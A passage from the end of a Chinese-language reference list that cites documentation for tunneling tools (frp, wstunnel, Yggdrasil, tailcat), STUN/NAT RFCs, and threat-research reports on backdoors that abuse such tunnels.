- [50] [frp SSH 隧道网关](https://gofrp.org/en/docs/features/common/ssh/)
- [51] [QEMU 网络文档](https://www.qemu.org/docs/master/system/devices/net.html)
- [52] [wstunnel 自述文件](https://github.com/erebe/wstunnel/blob/main/README.md)
- [53] [NetSPI BOFScale 源代码仓库](https://github.com/NetSPI/BOFscale)
- [54] [BOFScale：基于 BOF-PE 的 CDN 前置 Tailnet](https://www.netspi.com/blog/technical-blog/red-teaming/bofscale-a-cdn-fronted-tailnet-from-a-bof-pe/)
- [55] [Microsoft Learn - Dev Tunnels CLI 命令](https://learn.microsoft.com/en-us/azure/developer/dev-tunnels/cli-commands)
- [56] [V-E-O/rdp2tcp](https://github.com/V-E-O/rdp2tcp)
- [57] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [58] [NightEagle APT：GhostContainer 与隧道技术](https://securelist.com/tr/nighteagle-apt-ghostcontainer-and-tunneling/121323/)
- [59] [FortiGuard Labs - ClingSTUN Linux 后门滥用公共 STUN 基础设施](https://www.fortinet.com/blog/threat-research/clingstun-linux-backdoor-abuses-public-stun-infrastructure)
- [60] [RFC 8489 - NAT 会话穿越实用程序（STUN）](https://www.rfc-editor.org/rfc/rfc8489.html)
- [61] [RFC 4787 - 单播 UDP 的 NAT 行为要求](https://www.rfc-editor.org/rfc/rfc4787.html)
- [62] [Tailcat 自述文件](https://github.com/tailscale/tailcat/blob/main/README.md)
- [63] [Malwarebytes - Kothamine 恶意软件利用 Tailscale 的 tailcat 逃避网络检测](https://www.malwarebytes.com/blog/threat-intel/2026/09/kothamine-malware-uses-tailscales-tailcat-to-evade-network-detection)
- [64] [Yggstack 自述文件](https://github.com/yggdrasil-network/yggstack)
- [65] [Yggdrasil 配置：连接到对等节点](https://yggdrasil-network.github.io/configuration.html)
- [66] [Yggdrasil 常见问题：匿名性与对等连接](https://yggdrasil-network.github.io/faq.html)
- [67] [ESET Research：支持 Yggdrasil 的 MythicRatatoskr 后门](https://www.welivesecurity.com/en/eset-research/mythicratatoskr-yggdrasil-enabled-backdoor-deployed-uac0099-sandworm-collaboration)
- [68] [Check Point Research - 并非所有闪闪发光的东西都是金子](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
